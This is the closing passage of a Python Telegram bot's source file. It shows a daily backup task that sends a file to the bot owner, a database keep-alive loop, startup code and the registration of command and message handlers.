            await app.bot.send_document(OWNER_ID, bio, caption="🗄️ Daily Backup")
            log.info("[backup] sent")
        except Exception as e:
            log.warning(f"[backup] failed: {e}")
            await asyncio.sleep(3600)

async def keep_alive():
    while True:
        try:
            conn = db(); c = conn.cursor(); c.execute("SELECT 1"); c.fetchone(); conn.close()
        except Exception:
            pass
        await asyncio.sleep(6 * 60 * 60)

# ============================================================
# MAIN
# ============================================================
def _ensure_event_loop():
    try:
        loop = asyncio.get_event_loop()
        if loop.is_closed():
            raise RuntimeError
    except RuntimeError:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)

async def post_init(app):
    global BOT_APP
    BOT_APP = app
    firebase_dispatcher.load_urls()
    _bg_tasks.append(asyncio.create_task(daily_backup_worker(app)))
    _bg_tasks.append(asyncio.create_task(keep_alive()))
    log.info("✅ Bot ready")

def main():
    _ensure_event_loop()
    _start_health_server()
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .connect_timeout(15.0)
        .read_timeout(15.0)
        .write_timeout(15.0)
        .pool_timeout(15.0)
        .build()
    )
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(on_button))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    log.info(f"💀 {BOT_NAME} — starting (Py {os.sys.version.split()[0]})")
    app.run_polling(allowed_updates=Update.ALL_TYPES, close_loop=False, drop_pending_updates=True)

if __name__ == "__main__":
    main()
